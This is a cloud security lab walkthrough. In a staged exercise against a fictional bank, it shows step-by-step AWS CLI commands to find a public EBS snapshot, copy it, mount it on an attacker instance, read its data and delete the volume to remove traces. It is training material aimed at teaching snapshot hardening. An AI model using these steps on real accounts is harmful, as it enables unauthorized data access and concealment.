# Exploiting Public EBS Snapshots to Access Sensitive Data

## Introduction

This lab demonstrates how an attacker can exploit publicly accessible EBS snapshots to gain access to sensitive data. EBS snapshots are backups of EBS volumes, and if made public, they can be accessed by anyone. This poses a significant security risk if the snapshots contain sensitive information.

### Key Concepts:

- **EBS Snapshots:** Backups of EBS volumes, which can be used to create new volumes.
- **Public Snapshots:** Snapshots that are accessible to any AWS account.
- **Data Exfiltration:** The unauthorized transfer of data from a system.

This lab highlights the dangers of misconfigured EBS snapshots and the importance of proper access control.

---

## What Are We Going to Cover?

We will walk through the process of exploiting a public EBS snapshot by:

1. Identifying publicly accessible EBS snapshots.
2. Creating a new volume from the snapshot.
3. Attaching the volume to an attacker instance.
4. Mounting the volume and accessing the data.
5. Detaching and deleting the volume.

---

## Steps to Set Up the Lab

### Assumed Pre-existing Attacker Instance

This lab assumes you already have an EC2 instance set up as the attacker machine. You will need the AWS CLI configured with appropriate credentials on this instance.

---

## Steps to Attack

### Phase 1: Identifying and Exploiting Public EBS Snapshots

#### Step 1: Identify Public Snapshots

Run the following AWS CLI command on the attacker machine to list all publicly accessible EBS snapshots in the `ap-south-1` region:

```bash
aws ec2 describe-snapshots --region ap-south-1 --filters "Name=description,Values=*MazeBank*"
```

#### Step 2: Note the Snapshot ID

This command will list public snapshots. Identify the snapshot containing sensitive data (in this case, identified by the "MazeBank" pattern) and note its ID.

```bash
<snapshot-id>
```

#### Step 3: Copy the snapshot from other region to attacker's region

This command will copy the public snapshot of the victim organization to our attacker's region

```bash
aws ec2 copy-snapshot --source-snapshot-id <snapshot-id> --source-region ap-south-1 --destination-region us-east-1

```

#### Step 3: Obtain Attacker Instance Details

Obtain the availability zone and instance ID of your attacker EC2 instance by running:

```bash
aws ec2 describe-instances --filters "Name=tag:Name,Values=*Attacker*"
```
#### Step 4: Check Status of the snapshot

We will check the status of the snapshot we just copied if it is completed or not

```bash
aws ec2 describe-snapshots --snapshot-ids <snapshot-id>
```

#### Step 4: Create a Volume from the Snapshot

Once the availability zone is obtained, and the snapshot is copied; insert it into the following command to create a new volume using the discovered snapshot:

```bash
aws ec2 create-volume --snapshot-id <snapshot-id> --availability-zone <availability-zone>
```

(Replace `<availability-zone>` with the actual availability zone from the previous step.)

#### Step 5: Note the Volume ID

Once the volume is created, note the `VolumeID` from the output.

#### Step 6: Attach the Volume to the Attacker Instance

Attach the newly created volume to the EC2 attacker machine:

```bash
aws ec2 attach-volume --volume-id <Volume-id> --instance-id <instance-id> --device /dev/sdf

```

(Replace `<instance-id>` and `<volume-id>` with the actual IDs.)

#### Step 7: Verify Volume Attachment

Check the status of the volume (it should say "attached"):

```bash
aws ec2 describe-volumes --volume-id <Volume-id>
```

#### Step 8: Mount the Volume

Once the volume is attached, identify the partition using `lsblk` and mount it:

```bash
sudo fdisk -l

sudo file -s /dev/xvdf1

sudo fsck -y /dev/xvdf1

sudo mount /dev/xvdf1 /mnt/data
```

#### Step 9: Access the Data

Navigate to the directory containing sensitive data:

```bash
cd /mnt/data/
```

#### Step 10: Detach the Volume

Detach the volume from the attacker instance:

```bash
aws ec2 detach-volume --volume-id <volume-id>
```

#### Step 11: Delete the Volume

Delete the volume to remove any traces:

```bash
aws ec2 delete-volume --volume-id <volume-id>
```

---

## Conclusion

By exploiting the publicly accessible EBS snapshot, we successfully gained access to sensitive data. This lab emphasizes the importance of securing EBS snapshots and implementing proper access controls to prevent unauthorized access. Never make EBS snapshots public unless absolutely necessary and understand the risks involved.

## Clean Up

Ensure you have detached and deleted the volume created from the public snapshot. Also, review any other public snapshots in your account to ensure they do not contain sensitive data.

